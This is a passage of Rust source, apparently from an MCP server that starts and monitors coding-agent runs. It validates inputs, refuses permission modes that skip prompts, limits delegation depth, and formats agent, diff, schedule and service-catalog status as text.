    if t.chars().any(|c| c.is_control() && c != '\n' && c != '\t') {
        return Err(bad(format!("`{field}` contains control characters")));
    }
    Ok(t.to_owned())
}

fn opt_text(field: &str, s: Option<&str>, max: usize) -> Result<Option<String>, ToolError> {
    s.map(str::trim)
        .filter(|s| !s.is_empty())
        .map(|s| text(field, s, max))
        .transpose()
}

/// A work run's id (`la-r023-ids-writer`, as `lane` spells it).
fn work_ref(s: &str) -> Result<String, ToolError> {
    let s = s.trim();
    if !word(s, 80, b"-_.:") {
        return Err(bad(
            "`job_id` is a work run id (la-r…) from work_start or work_list",
        ));
    }
    Ok(s.to_owned())
}

/// An absolute path on nezopt without `..`.
fn abs_path(field: &str, s: &str) -> Result<String, ToolError> {
    let s = s.trim();
    if !s.starts_with('/') || s.len() > 1024 || s.contains('\0') || s.split('/').any(|p| p == "..")
    {
        return Err(bad(format!(
            "`{field}` must be an absolute path on nezopt, without .."
        )));
    }
    Ok(s.to_owned())
}

/// A path relative to a workspace (agentd also refuses anything outside it).
fn rel_path(s: &str) -> Result<String, ToolError> {
    let s = s.trim();
    if s.starts_with('/') || s.len() > 1024 || s.contains('\0') || s.split('/').any(|p| p == "..") {
        return Err(bad("`path` is relative to the workspace, without .."));
    }
    Ok(s.to_owned())
}

fn provider_id(s: &str) -> Result<&str, ToolError> {
    let s = s.trim();
    if !word(s, 32, b"-") || !s.starts_with(|c: char| c.is_ascii_lowercase()) {
        return Err(bad(
            "`provider` is a provider id such as qoder, lucinacode, claude, codex, opencode, cursor or copilot",
        ));
    }
    if UNSUPERVISED.contains(&s) {
        return Err(bad(format!(
            "{s} runs without permission prompts, so it can't be started from the MCP. Use qoder (the free one), lucinacode (the local Qwen), claude, codex, opencode, cursor or copilot, or leave `provider` out for \"auto\"."
        )));
    }
    Ok(s)
}

/// The provider `agent_run` runs: `"auto"` when the caller names none (agentd resolves
/// it, the free agents first), `"qwen"` as the alias for the local model, and anything else [`provider_id`] checks against the daemon.
fn run_provider(asked: Option<&str>) -> Result<String, ToolError> {
    let s = asked
        .map(str::trim)
        .filter(|s| !s.is_empty())
        .unwrap_or(AUTO_PROVIDER);
    if s == AUTO_PROVIDER {
        return Ok(AUTO_PROVIDER.to_owned());
    }
    if s == "qwen" {
        return Ok(QWEN_PROVIDER.to_owned());
    }
    provider_id(s).map(str::to_owned)
}

/// The lane `work_start` runs on (default the free qoder lane). Only the free lanes:
/// a paid one is refused here as agentd refuses it.
fn work_lane(asked: Option<&str>) -> Result<String, ToolError> {
    let s = asked
        .map(str::trim)
        .filter(|s| !s.is_empty())
        .unwrap_or("qoder");
    match WORK_LANES.iter().find(|l| l.eq_ignore_ascii_case(s)) {
        Some(l) => Ok((*l).to_owned()),
        None => Err(bad(format!(
            "`lane` is one of {} (qoder is the free one). A paid lane is the owner's.",
            WORK_LANES.join(", ")
        ))),
    }
}

/// The project group `project_create` starts a project in (default Personal).
fn project_group(asked: Option<&str>) -> Result<String, ToolError> {
    let s = asked
        .map(str::trim)
        .filter(|s| !s.is_empty())
        .unwrap_or("Personal");
    match PROJECT_GROUPS.iter().find(|g| g.eq_ignore_ascii_case(s)) {
        Some(g) => Ok((*g).to_owned()),
        None => Err(bad(format!(
            "`group` is one of: {}.",
            PROJECT_GROUPS.join(", ")
        ))),
    }
}

/// The caller's labels, checked, plus the ones only this module sets.
fn run_labels(
    c: &Caller,
    extra: Option<BTreeMap<String, String>>,
) -> Result<BTreeMap<String, String>, ToolError> {
    let extra = extra.unwrap_or_default();
    if extra.len() > 8 {
        return Err(bad("at most 8 labels"));
    }
    let mut out = BTreeMap::new();
    for (k, v) in extra {
        let reserved = k.starts_with("lucina.") || k.starts_with("paseo.");
        if reserved || !word(&k, 64, b"._-") || k.bytes().any(|b| b.is_ascii_uppercase()) {
            return Err(bad(format!("label {k:?}: keys are a-z, 0-9, '.', '_', '-' and can't start with lucina. or paseo.")));
        }
        if v.chars().count() > 200 || v.chars().any(char::is_control) {
            return Err(bad(format!("label {k:?}: values are up to 200 characters")));
        }
        out.insert(k, v);
    }
    out.insert(LABEL_ORIGIN.into(), format!("mcp:{}", c.name));
    out.insert(LABEL_CALLER.into(), c.name.clone());
    out.insert(LABEL_TOKEN.into(), c.id.clone());
    out.insert(LABEL_DEPTH.into(), (c.depth + 1).to_string());
    Ok(out)
}

/// Starting agents (or schedules) from a caller at the depth limit is refused.
fn may_delegate(c: &Caller) -> Result<(), ToolError> {
    if c.depth >= MAX_DEPTH {
        return Err(bad(
            "This connection belongs to an agent run, and agents started from the MCP can't start further agents (delegation depth is limited to 1). Do the work yourself, or report back to whoever started you.",
        ));
    }
    Ok(())
}

/// The permission mode for an MCP run on this provider (from `/providers`):
/// the asked one or the provider's default, never one marked dangerous.
fn pick_mode(provider: &Value, asked: Option<&str>) -> Result<Option<String>, ToolError> {
    let id = provider["id"].as_str().unwrap_or("?");
    let modes = provider["modes"].as_array().cloned().unwrap_or_default();
    let safe = |m: &Value| m["colorTier"].as_str() != Some("dangerous");
    let safe_ids = || {
        modes
            .iter()
            .filter(|m| safe(m))
            .filter_map(|m| m["id"].as_str())
            .collect::<Vec<_>>()
            .join(", ")
    };
    if let Some(a) = asked {
        let Some(m) = modes.iter().find(|m| m["id"].as_str() == Some(a)) else {
            return Err(bad(if modes.is_empty() {
                format!("{id} has no permission modes; leave `mode` out.")
            } else {
                format!("{id} has no mode {a:?}. Its modes: {}.", safe_ids())
            }));
        };
        if !safe(m) {
            return Err(bad(format!(
                "Mode {a:?} skips permission prompts, so runs from the MCP can't use it. Pick one of: {}.",
                safe_ids()
            )));
        }
        return Ok(Some(a.to_owned()));
    }
    if modes.is_empty() {
        return Ok(None);
    }
    let default = provider["defaultModeId"].as_str();
    modes
        .iter()
        .filter(|m| safe(m))
        .find(|m| m["id"].as_str() == default)
        .or_else(|| modes.iter().find(|m| safe(m)))
        .and_then(|m| m["id"].as_str())
        .map(|m| Some(m.to_owned()))
        .ok_or_else(|| {
            bad(format!(
                "{id} has no mode that keeps permission prompts, so it can't run from the MCP."
            ))
        })
}

/// May this caller change or remove `schedule`? Only its own (fail closed). agentd
/// checks again: it records the creator (`createdBy: mcp:<token id>`).
pub fn may_change_schedule(c: &Caller, schedule: &Value) -> bool {
    schedule["labels"][LABEL_TOKEN].as_str() == Some(c.id.as_str())
}

/// `0 7 * * 1-5 (Europe/Rome)` or `every 5m`, from agentd's schedule `cadence`.
fn cadence_text(s: &Value) -> Option<String> {
    let c = &s["cadence"];
    match c["type"].as_str()? {
        "cron" => Some(match c["timezone"].as_str() {
            Some(tz) => format!("{} ({tz})", str_of(c, "expression")),
            None => str_of(c, "expression").to_owned(),
        }),
        "every" => Some(format!(
            "every {} min",
            c["everyMs"].as_u64().unwrap_or(0) / 60_000
        )),
        _ => None,
    }
}

/// One `schedules_list` line.
fn schedule_line(c: &Caller, s: &Value) -> String {
    let mine = if may_change_schedule(c, s) {
        " (yours)"
    } else {
        ""
    };
    let target = match s["target"]["type"].as_str() {
        Some("agent") => "heartbeat".to_owned(),
        _ => s["target"]["config"]["provider"]
            .as_str()
            .unwrap_or("agent")
            .to_owned(),
    };
    format!(
        "- {} · {} · {} · {} · next {} · {}{mine}",
        str_of(s, "id"),
        cadence_text(s).unwrap_or_default(),
        target,
        str_of(s, "status"),
        s["nextRunAt"].as_str().unwrap_or("-"),
        s["name"]
            .as_str()
            .or_else(|| s["prompt"].as_str())
            .unwrap_or("")
            .chars()
            .take(120)
            .collect::<String>()
    )
}

fn wait_secs(v: Option<u64>, default: u64) -> u64 {
    v.unwrap_or(default).min(MAX_WAIT_SECS)
}

// -- formatting -----------------------------------------------------------------

fn clip(s: &str) -> String {
    if s.chars().count() <= MAX_TEXT {
        return s.to_owned();
    }
    s.chars().take(MAX_TEXT).collect::<String>() + "\n[truncated]"
}

/// The end of `s`, for logs and last messages.
fn clip_tail(s: &str, max: usize) -> String {
    let n = s.chars().count();
    if n <= max {
        return s.to_owned();
    }
    format!(
        "[… {} earlier characters cut]\n{}",
        n - max,
        s.chars().skip(n - max).collect::<String>()
    )
}

fn str_of<'a>(v: &'a Value, k: &str) -> &'a str {
    v[k].as_str().unwrap_or("")
}

fn short(v: &Value) -> String {
    v["shortId"]
        .as_str()
        .map(str::to_owned)
        .unwrap_or_else(|| str_of(v, "id").chars().take(8).collect())
}

fn provider_model(v: &Value) -> String {
    match v["model"].as_str() {
        Some(m) if !m.is_empty() => format!("{}/{m}", str_of(v, "provider")),
        _ => str_of(v, "provider").to_owned(),
    }
}

/// The first non-empty string among `v`'s paths (`"a/b"` walks two keys), or `""`.
/// A path that does not lead anywhere reads as an absent field, so an older daemon
/// simply leaves a line out.
fn first_str(v: &Value, paths: &[&str]) -> String {
    for p in paths {
        let mut cur = v;
        let mut object = true;
        for k in p.split('/') {
            object = cur.is_object();
            if !object {
                break;
            }
            cur = &cur[k];
        }
        if object {
            if let Some(s) = cur.as_str().filter(|s| !s.is_empty()) {
                return s.to_owned();
            }
        }
    }
    String::new()
}

/// Where a run sits in agentd's queue: its `queuePosition`, or the label agentd
/// spells the same thing with.
fn queue_position(v: &Value) -> Option<u64> {
    v["queuePosition"].as_u64().or_else(|| {
        v["labels"][LABEL_QUEUE_POSITION]
            .as_str()
            .and_then(|s| s.parse().ok())
    })
}

/// What agentd's own labels say about a run: queued (with its position), fallen back
/// from another provider, browser research on.
fn label_notes(v: &Value) -> Vec<String> {
    let labels = &v["labels"];
    let mut out: Vec<String> = Vec::new();
    if labels[LABEL_QUEUED].as_str() == Some("true") {
        out.push(match queue_position(v) {
            Some(p) => format!("queued (#{p})"),
            None => "queued".to_owned(),
        });
    }
    if let Some(from) = labels[LABEL_FALLBACK].as_str().filter(|f| !f.is_empty()) {
        out.push(format!("fallback from {from}"));
    }
    if labels[LABEL_BROWSER].as_str() == Some("true") {
        out.push("browser research".to_owned());
    }
    out
}

/// One agent line for lists.
fn item_line(v: &Value) -> String {
    let mut out = format!(
        "- {} {} · {} · {}",
        short(v),
        v["title"].as_str().unwrap_or("(untitled)"),
        provider_model(v),
        str_of(v, "status"),
    );
    if let Some(b) = v["bucket"].as_str() {
        out.push_str(&format!(" ({b})"));
    }
    if v["requiresAttention"] == true {
        out.push_str(&format!(
            ", needs attention: {}",
            v["attentionReason"].as_str().unwrap_or("yes")
        ));
    }
    let notes = label_notes(v);
    if !notes.is_empty() {
        out.push_str(&format!(" · {}", notes.join(" · ")));
    }
    out.push_str(&format!(
        " · {} · updated {}",
        str_of(v, "cwd"),
        str_of(v, "updatedAt")
    ));
    if let Some(c) = v["labels"][LABEL_CALLER].as_str() {
        out.push_str(&format!(" · started by {c} (MCP)"));
    }
    out.push_str(&format!(" · id {}", str_of(v, "id")));
    out
}

fn permission_line(p: &Value) -> String {
    let what = p["title"]
        .as_str()
        .or_else(|| p["name"].as_str())
        .unwrap_or("permission");
    let mut out = format!("- {} · {what}", str_of(p, "id"));
    if let Some(d) = p["description"].as_str().filter(|d| !d.is_empty()) {
        out.push_str(&format!(": {}", d.chars().take(300).collect::<String>()));
    }
    if let Some(a) = p["agentId"].as_str() {
        out.push_str(&format!(" · agent {a}"));
    }
    if let Some(s) = p["status"].as_str() {
        out.push_str(&format!(" · {s}"));
    }
    if let Some(e) = p["expiresAt"].as_str() {
        out.push_str(&format!(" · expires {e}"));
    }
    out
}

const OWNER_ANSWERS: &str = "Only the owner can answer permission requests (Secretary app, or `lagent permit` on nezopt); tell them, then agent_wait again.";

fn gate_line(g: &Value) -> Option<String> {
    if !g.is_object() {
        return None;
    }
    let verdict = g["verdict"]
        .as_str()
        .or_else(|| g["status"].as_str())
        .unwrap_or("done");
    let reason = g["reason"]
        .as_str()
        .or_else(|| g["summary"].as_str())
        .unwrap_or("");
    Some(format!(
        "Finished-run gate: {verdict}{}",
        if reason.is_empty() {
            String::new()
        } else {
            format!(" ({reason})")
        }
    ))
}

/// `/wait`'s result (`{status, error, lastMessage, final}`) in words.
fn wait_text(v: &Value, waited: u64) -> String {
    let snap = &v["final"];
    let id = str_of(snap, "id");
    let last = v["lastMessage"]
        .as_str()
        .map(str::trim)
        .filter(|m| !m.is_empty());
    let mut out = match str_of(v, "status") {
        "idle" => "It finished its turn and is idle.".to_owned(),
        "error" => format!("It stopped with an error: {}", v["error"].as_str().unwrap_or("unknown error")),
        "permission" => {
            let mut s = "It is waiting for a permission answer:".to_owned();
            for p in snap["pendingPermissions"].as_array().into_iter().flatten() {
                s.push('\n');
                s.push_str(&permission_line(p));
            }
            s.push('\n');
            s.push_str(OWNER_ANSWERS);
            s
        }
        "timeout" => format!(
            "Still working after {waited} s. Call agent_wait with agent_id \"{id}\" to wait more, or agent_logs to see what it is doing."
        ),
        other => format!("Status: {other}."),
    };
    if let Some(g) = gate_line(&snap["gate"]) {
        out.push('\n');
        out.push_str(&g);
    }
    if let Some(m) = last {
        out.push_str("\n\nIts latest message:\n");
        out.push_str(&clip_tail(m, 6000));
    }
    out
}

/// `GET /agents/{id}` (a snapshot) in words.
fn snapshot_text(v: &Value) -> String {
    let mut out = format!(
        "Agent {} — {}\nid: {}\nprovider: {}\nstatus: {}\ncwd: {}\n",
        short(v),
        v["title"].as_str().unwrap_or("(untitled)"),
        str_of(v, "id"),
        provider_model(v),
        str_of(v, "status"),
        str_of(v, "cwd"),
    );
    for n in label_notes(v) {
        out.push_str(&format!("{n}\n"));
    }
    if let Some(w) = v["workspaceId"].as_str() {
        out.push_str(&format!("workspace: {w}\n"));
    }
    if let Some(m) = v["currentModeId"].as_str() {
        out.push_str(&format!("mode: {m}\n"));
    }
    out.push_str(&format!(
        "created: {} · updated: {}\n",
        str_of(v, "createdAt"),
        str_of(v, "updatedAt")
    ));
    if let Some(a) = v["archivedAt"].as_str() {
        out.push_str(&format!("archived: {a}\n"));
    }
    if v["requiresAttention"] == true {
        out.push_str(&format!(
            "needs attention: {}\n",
            v["attentionReason"].as_str().unwrap_or("yes")
        ));
    }
    if let Some(e) = v["lastError"].as_str() {
        out.push_str(&format!("last error: {e}\n"));
    }
    if let Some(u) = v["lastUsage"].as_object() {
        let n = |k: &str| u.get(k).and_then(Value::as_u64).unwrap_or(0);
        out.push_str(&format!(
            "last turn: {} input / {} output tokens\n",
            n("inputTokens"),
            n("outputTokens")
        ));
    }
    if let Some(g) = gate_line(&v["gate"]) {
        out.push_str(&g);
        out.push('\n');
    }
    if let Some(labels) = v["labels"].as_object().filter(|l| !l.is_empty()) {
        let l: Vec<String> = labels
            .iter()
            .map(|(k, v)| format!("{k}={}", v.as_str().unwrap_or("")))
            .collect();
        out.push_str(&format!("labels: {}\n", l.join(", ")));
    }
    let pending = v["pendingPermissions"]
        .as_array()
        .cloned()
        .unwrap_or_default();
    if !pending.is_empty() {
        out.push_str("pending permissions:\n");
        for p in &pending {
            out.push_str(&permission_line(p));
            out.push('\n');
        }
        out.push_str(OWNER_ANSWERS);
        out.push('\n');
    }
    out
}

fn workspace_line(w: &Value) -> String {
    let mut out = format!(
        "- {} · {} · project {} · ",
        str_of(w, "workspaceId"),
        w["name"]
            .as_str()
            .or_else(|| w["title"].as_str())
            .unwrap_or("(untitled)"),
        str_of(w, "projectDisplayName"),
    );
    match w["branch"].as_str() {
        Some(b) => out.push_str(&format!("branch {b}")),
        None => out.push_str(str_of(w, "isolation")),
    }
    if let Some(b) = w["baseRef"].as_str() {
        out.push_str(&format!(" from {}", b.trim_start_matches("refs/heads/")));
    }
    out.push_str(&format!(" · {}", str_of(w, "cwd")));
    if w["cwdExists"].as_bool() == Some(false) {
        out.push_str(" · [missing on disk]");
    }
    if let Some(s) = w["setup"]["status"].as_str().filter(|s| *s != "none") {
        out.push_str(&format!(" · setup {s}"));
    }
    out
}

/// agentd's parsed diff (`{files: [{path, additions, deletions, hunks: [{lines}]}]}`) as text.
fn diff_text(v: &Value, mode: &str, only: Option<&str>) -> String {
    let files: Vec<&Value> = v["files"]
        .as_array()
        .into_iter()
        .flatten()
        .filter(|f| only.is_none_or(|p| f["path"].as_str() == Some(p)))
        .collect();
    let adds: u64 = files.iter().filter_map(|f| f["additions"].as_u64()).sum();
    let dels: u64 = files.iter().filter_map(|f| f["deletions"].as_u64()).sum();
    let mut out = format!(
        "{} file(s) changed, +{adds} -{dels} ({mode}) in {}\n",
        files.len(),
        str_of(v, "cwd")
    );
    if v["diffTooLarge"] == true {
        out.push_str("The diff is too large to show in full.\n");
    }
    if let Some(e) = v["error"].as_str() {
        out.push_str(&format!("error: {e}\n"));
    }
    for f in files {
        let mut tag = String::new();
        if f["isNew"] == true {
            tag.push_str(" (new)");
        }
        if f["isDeleted"] == true {
            tag.push_str(" (deleted)");
        }
        out.push_str(&format!(
            "\n### {}{tag} +{} -{}\n",
            str_of(f, "path"),
            f["additions"].as_u64().unwrap_or(0),
            f["deletions"].as_u64().unwrap_or(0)
        ));
        for h in f["hunks"].as_array().into_iter().flatten() {
            for l in h["lines"].as_array().into_iter().flatten() {
                let c = str_of(l, "content");
                let line = match str_of(l, "type") {
                    "header" => c.to_owned(),
                    "add" => format!("+{c}"),
                    "remove" => format!("-{c}"),
                    _ => format!(" {c}"),
                };
                out.push_str(&line);
                out.push('\n');
            }
        }
    }
    clip(&out)
}

/// The activity log (`lagent logs`): Paseo's curator over the projected timeline.
pub fn logs_text(timeline: &Value, tail: usize) -> Result<String, ToolError> {
    let rows: Vec<TimelineRow> = serde_json::from_value(timeline["rows"].clone()).map_err(|e| {
        bad(format!(
            "Lucina Agents sent a timeline this tool can't read ({e})"
        ))
    })?;
    let items: Vec<_> = project_rows(&rows).into_iter().map(|e| e.item).collect();
    if items.is_empty() {
        return Ok("(nothing in the log yet)".to_owned());
    }
    let text = curate_activity(
        &items,
        &CurateOptions {
            max_items: tail,
            ..CurateOptions::default()
        },
    );
    Ok(clip_tail(&text, MAX_TEXT))
}

// -- errors -----------------------------------------------------------------------

/// For routes added after older daemons: answer `"this daemon is older than the tool"` on 404.
fn older_or_refusal(e: BackendError) -> ToolError {
    if e.status == 404 {
        return bad("this daemon is older than the tool");
    }
    refusal(e)
}

fn left_text(v: &Value) -> String {
    let rows = v["rows"].as_array().cloned().unwrap_or_default();
    let total = v["totalCount"].as_u64().unwrap_or(rows.len() as u64);
    let merged_clean = v["mergedCleanCount"].as_u64().unwrap_or(0);
    let mut out = format!("{total} row(s)");
    if merged_clean > 0 {
        out.push_str(&format!(", {merged_clean} merged clean"));
    }
    if let Some(ms) = v["elapsedMs"].as_u64() {
        out.push_str(&format!(" ({ms} ms)"));
    }
    out.push('\n');
    for r in &rows {
        let mut parts = Vec::new();
        let label = match (r["repo"].as_str(), r["name"].as_str()) {
            (Some(repo), Some(name)) => format!("{repo}/{name}"),
            (None, Some(name)) => name.to_owned(),
            (Some(repo), None) => repo.to_owned(),
            (None, None) => r["path"].as_str().unwrap_or("-").to_owned(),
        };
        parts.push(label);
        if let Some(b) = r["branch"].as_str() {
            parts.push(b.to_owned());
        }
        if let Some(u) = r["uncommitted"].as_u64().filter(|n| *n > 0) {
            parts.push(format!("{u} uncommitted"));
        }
        if let Some(ah) = r["ahead"].as_u64().filter(|n| *n > 0) {
            parts.push(format!("+{ah}"));
        }
        if r["merged"].as_bool() == Some(true) {
            parts.push("merged".to_owned());
        }
        if let Some(end) = r["agentEnd"].as_str() {
            parts.push(end.to_owned());
        }
        if let Some(leads) = r["leads"].as_array().filter(|a| !a.is_empty()) {
            let ls: Vec<&str> = leads.iter().filter_map(Value::as_str).collect();
            if !ls.is_empty() {
                parts.push(format!("lead={}", ls.join(",")));
            }
        }
        if let Some(next) = r["next"].as_str() {
            parts.push(format!("next: {next}"));
        }
        if let Some(err) = r["gitError"].as_str() {
            parts.push(format!("gitError: {err}"));
        }
        out.push_str(&format!("- {}\n", parts.join(" · ")));
    }
    out.trim_end().to_owned()
}

fn resume_text(v: &Value) -> String {
    let dry = v["dryRun"].as_bool().unwrap_or(false);
    let items = v["items"].as_array().cloned().unwrap_or_default();
    let started = v["started"].as_array().map(Vec::len).unwrap_or(0);
    let queued = v["queued"].as_array().map(Vec::len).unwrap_or(0);
    let skipped = v["skipped"].as_array().map(Vec::len).unwrap_or(0);
    let mut out = format!(
        "{}{} item(s): {started} started, {queued} queued, {skipped} skipped\n",
        if dry { "dry run · " } else { "" },
        items.len()
    );
    for it in &items {
        let mut parts = vec![
            it["label"]
                .as_str()
                .or_else(|| it["target"].as_str())
                .or_else(|| it["agentId"].as_str())
                .unwrap_or("-")
                .to_owned(),
            it["status"].as_str().unwrap_or("-").to_owned(),
        ];
        if let Some(nid) = it["newAgentId"].as_str() {
            parts.push(format!("-> {nid}"));
        }
        if let Some(p) = it["provider"].as_str() {
            match it["model"].as_str() {
                Some(m) => parts.push(format!("{p}/{m}")),
                None => parts.push(p.to_owned()),
            }
        }
        if let Some(r) = it["reason"].as_str() {
            parts.push(r.to_owned());
        }
        if let Some(e) = it["error"].as_str() {
            parts.push(format!("error: {e}"));
        }
        out.push_str(&format!("- {}\n", parts.join(" · ")));
    }
    out.trim_end().to_owned()
}

fn shelf_text(v: &Value) -> String {
    let dry = v["dryRun"].as_bool().unwrap_or(false);
    let action = v["action"].as_str().unwrap_or("archive");
    let done = v["done"].as_array().cloned().unwrap_or_default();
    let skipped = v["skipped"].as_array().cloned().unwrap_or_default();
    let not_found = v["notFound"].as_array().cloned().unwrap_or_default();
    let verb = match (action, dry) {
        ("unarchive", true) => "Would unarchive",
        ("unarchive", false) => "Unarchived",
        (_, true) => "Would archive",
        (_, false) => "Archived",
    };
    let mut out = format!("{verb} {} agent(s)", done.len());
    if !skipped.is_empty() {
        out.push_str(&format!(", skipped {}", skipped.len()));
    }
    if !not_found.is_empty() {
        out.push_str(&format!(", not found {}", not_found.len()));
    }
    out.push('\n');
    for i in &done {
        out.push_str(&format!(
            "- {} · {} · {}",
            i["shortId"].as_str().unwrap_or(""),
            i["title"].as_str().unwrap_or("-"),
            i["status"].as_str().unwrap_or("")
        ));
        if let Some(w) = i["warning"].as_str() {
            out.push_str(&format!(" · Warning: {w}"));
        }
        out.push('\n');
    }
    for i in &skipped {
        out.push_str(&format!(
            "- skipped {} ({}): {}\n",
            i["shortId"].as_str().unwrap_or(""),
            i["status"].as_str().unwrap_or(""),
            i["reason"].as_str().unwrap_or("")
        ));
    }
    if !not_found.is_empty() {
        let nf: Vec<&str> = not_found.iter().filter_map(Value::as_str).collect();
        out.push_str(&format!("Not found: {}\n", nf.join(", ")));
    }
    out.trim_end().to_owned()
}

/// A refusal the model can act on.
fn refusal(e: BackendError) -> ToolError {
    let msg = e.message.clone();
    bad(match e.code.as_str() {
        "agents_not_configured" => {
            "Lucina Agents isn't connected to this Lucina MCP server yet (no agents token). Ask the owner.".to_owned()
        }
        "AGENT_NOT_FOUND" => format!("{msg}. agents_list (or agents_search) shows the ids."),
        "AGENT_AMBIGUOUS" => format!("{msg}. Give more characters of the id."),
        "WORKSPACE_NOT_FOUND" => format!("{msg}. workspaces_list shows the workspaces."),
        "TERMINAL_NOT_FOUND" => format!("{msg}. terminal_list shows the terminals you can use."),
        "TERMINAL_FORBIDDEN" | "TERMINAL_EXITED" | "WORKSPACE_SCRIPT_START_FAILED" | "WORKSPACE_SCRIPT_STOP_FAILED" => msg,
        "WORKSPACE_GUARD" => format!(
            "{msg}. From the MCP, agents run in a worktree: create one with workspace_create and pass its workspace_id."
        ),
        "PERMISSION_FORBIDDEN" | "OWNER_ONLY" => {
            format!("Only the owner can do that (Secretary app, or lagent on nezopt): {msg}")
        }
        "DELEGATION_DEPTH" => format!(
            "{msg}. This connection belongs to an agent run; only the owner's own clients start work."
        ),
        "WORK_NOT_FOUND" | "ID_NOT_FOUND" => format!("{msg}. id_list and work_list show the ids."),
        "INVALID_STATE" | "INVALID_REQUEST" | "UNKNOWN_PROVIDER" | "PROVIDER_ERROR" | "FILES_FAILED"
        | "WORKSPACE_INVALID" | "WORKSPACE_GIT_FAILED" | "PERMISSION_NOT_FOUND" => format!("{}: {msg}", e.code),
        _ if e.status == 404 || e.status == 405 => {
            "Lucina Agents isn't available on this server yet (no /v1/agents route).".to_owned()
        }
        _ => return e.into(),
    })
}

/// A 404/405 that means the route is not there yet (as opposed to `<KIND>_NOT_FOUND`).
fn route_missing(e: &BackendError, found_code: &str) -> bool {
    (e.status == 404 || e.status == 405) && e.code != found_code
}

// -- catalog ------------------------------------------------------------------------

fn catalog_id(s: &str) -> Result<&str, ToolError> {
    let s = s.trim();
    if word(s, 80, b"-_.@") {
        Ok(s)
    } else {
        Err(bad(
            "`id` is a catalog component id, e.g. pokoin-db-writer or pi-home",
        ))
    }
}

fn join_ids(v: &Value) -> String {
    v.as_array()
        .into_iter()
        .flatten()
        .filter_map(|x| x.as_str())
        .collect::<Vec<_>>()
        .join(", ")
}

fn finding_lines(findings: &Value) -> String {
    let mut out = String::new();
    for f in findings.as_array().into_iter().flatten() {
        out.push_str(&format!(
            "  - {} {}: {}\n",
            str_of(f, "level"),
            str_of(f, "what"),
            str_of(f, "detail")
        ));
    }
    out
}

/// One component, for a model deciding whether it is safe to act.
fn component_text(c: &Value) -> String {
    let st = &c["status"];
    let mut out = format!(
        "{} ({}) — {} / {}, {} on {}\nState: {}",
        str_of(c, "id"),
        c["name"].as_str().unwrap_or(str_of(c, "id")),
        str_of(c, "group"),
        str_of(c, "project"),
        str_of(c, "kind"),
        c["host"].as_str().unwrap_or("-"),
        st["effective"].as_str().unwrap_or("unknown"),
    );
    if st.is_object() {
        out.push_str(&format!(
            " (own check {}, since {})",
            str_of(st, "level"),
            str_of(st, "since")
        ));
        let by: Vec<&str> = st["impacted_by"]
            .as_array()
            .into_iter()
            .flatten()
            .filter_map(|x| x.as_str())
            .collect();
        if !by.is_empty() {
            out.push_str(&format!(", because of {}", by.join(" ← ")));
        }
    }
    out.push_str(&format!(". Criticality {}.\n", str_of(c, "criticality")));
    if let Some(d) = c["description"].as_str().filter(|d| !d.is_empty()) {
        out.push_str(&format!("{d}\n"));
    }
    out.push_str(&finding_lines(&st["findings"]));
    for (label, key) in [
        ("Units", "units"),
        ("Containers", "containers"),
        ("k8s", "k8s"),
        ("Serves", "serves"),
        ("Needs", "depends_on"),
        ("Uses", "soft_depends_on"),
    ] {
        let v = join_ids(&c[key]);
        if !v.is_empty() {
            out.push_str(&format!("{label}: {v}\n"));
        }
    }
    for g in c["depends_on_any"].as_array().into_iter().flatten() {
        out.push_str(&format!("Needs one of: {}\n", join_ids(g)));
    }
    let deps: Vec<String> = c["dependents"]
        .as_array()
        .into_iter()
        .flatten()
        .map(|d| format!("{} ({})", str_of(d, "id"), str_of(d, "how")))
        .collect();
    if !deps.is_empty() {
        out.push_str(&format!("Needed by: {}\n", deps.join(", ")));
    }
    if let Some(r) = c["repo"].as_str() {
        out.push_str(&format!(
            "Repo: {r}{}\n",
            c["branch"]
                .as_str()
                .map(|b| format!(", line {b}"))
                .unwrap_or_default()
        ));
    }
    if let Some(p) = c["path"].as_str() {
        out.push_str(&format!("Path: {p}\n"));
    }
    let d = &c["deploy"];
    if d.is_object() {
        let commit: String = str_of(d, "commit").chars().take(10).collect();
        out.push_str(&format!(
            "Last deploy: {} {commit} \"{}\" ({})\n",
            str_of(d, "target"),
            str_of(d, "subject"),
            str_of(d, "recorded")
        ));
    }
    for (label, key) in [
        ("Logs", "logs"),
        ("Restart", "restart"),
        ("Rollback", "rollback"),
    ] {
        if let Some(v) = c[key].as_str() {
            out.push_str(&format!("{label}: {v}\n"));
        }
    }
    if let Some(r) = c["runbook"].as_str().filter(|r| !r.trim().is_empty()) {
        out.push_str(&format!("Runbook:\n{}\n", r.trim()));
    }
    out
}

fn impact_line(i: &Value) -> String {
    let serves = join_ids(&i["serves"]);
    let via: Vec<&str> = i["via"]
        .as_array()
        .into_iter()
        .flatten()
        .filter_map(|x| x.as_str())
        .collect();
    format!(
        "- {} ({}){} via {}\n",
        str_of(i, "id"),
        str_of(i, "criticality"),
        if serves.is_empty() {
            String::new()
        } else {
            format!(", serves {serves}")
        },
        via.join(" ← ")
    )
}

fn impact_text(v: &Value) -> String {
    let down = join_ids(&v["down"]);
    let broken = v["broken"].as_array().cloned().unwrap_or_default();
    let degraded = v["degraded"].as_array().cloned().unwrap_or_default();
    if broken.is_empty() && degraded.is_empty() {
        return format!("If {down} went down, nothing else in the catalog depends on it.");
    }
    let mut out = format!(
        "If {down} went down: {} break, {} degrade.\n",
        broken.len(),
        degraded.len()
    );
    if !broken.is_empty() {
        out.push_str("Breaks:\n");
        broken.iter().for_each(|i| out.push_str(&impact_line(i)));
    }
    if !degraded.is_empty() {
        out.push_str("Degrades (still works, worse or with less redundancy):\n");
        degraded.iter().for_each(|i| out.push_str(&impact_line(i)));
    }
    let public = join_ids(&v["public_hostnames_broken"]);
    if !public.is_empty() {
        out.push_str(&format!("Public addresses that would fail: {public}\n"));
    }
    out
}

fn status_text(v: &Value) -> String {
    let problems = v["problems"].as_array().cloned().unwrap_or_default();
    if problems.is_empty() {
        return format!(
            "As of {} everything catalogued is healthy.",
            str_of(v, "generated_at")
        );
    }
    let mut out = format!(
        "As of {} ({} not healthy; drift: {} unknown, {} missing):\n",
        str_of(v, "generated_at"),
        problems.len(),
        v["drift"]["unknown"],
        v["drift"]["missing"]
    );
    for p in &problems {
        let by = join_ids(&p["impacted_by"]);
        let crit = p["criticality"].as_str().unwrap_or("-");
        if by.is_empty() {
            out.push_str(&format!(
                "- {} {} ({crit})\n",
                str_of(p, "effective"),
                str_of(p, "id")
            ));
            let bad: Vec<Value> = p["findings"]
                .as_array()
                .into_iter()
                .flatten()
                .filter(|f| f["level"] != "ok" && f["level"] != "idle")
                .cloned()
                .collect();
            out.push_str(&finding_lines(&json!(bad)));
        } else {
            out.push_str(&format!(
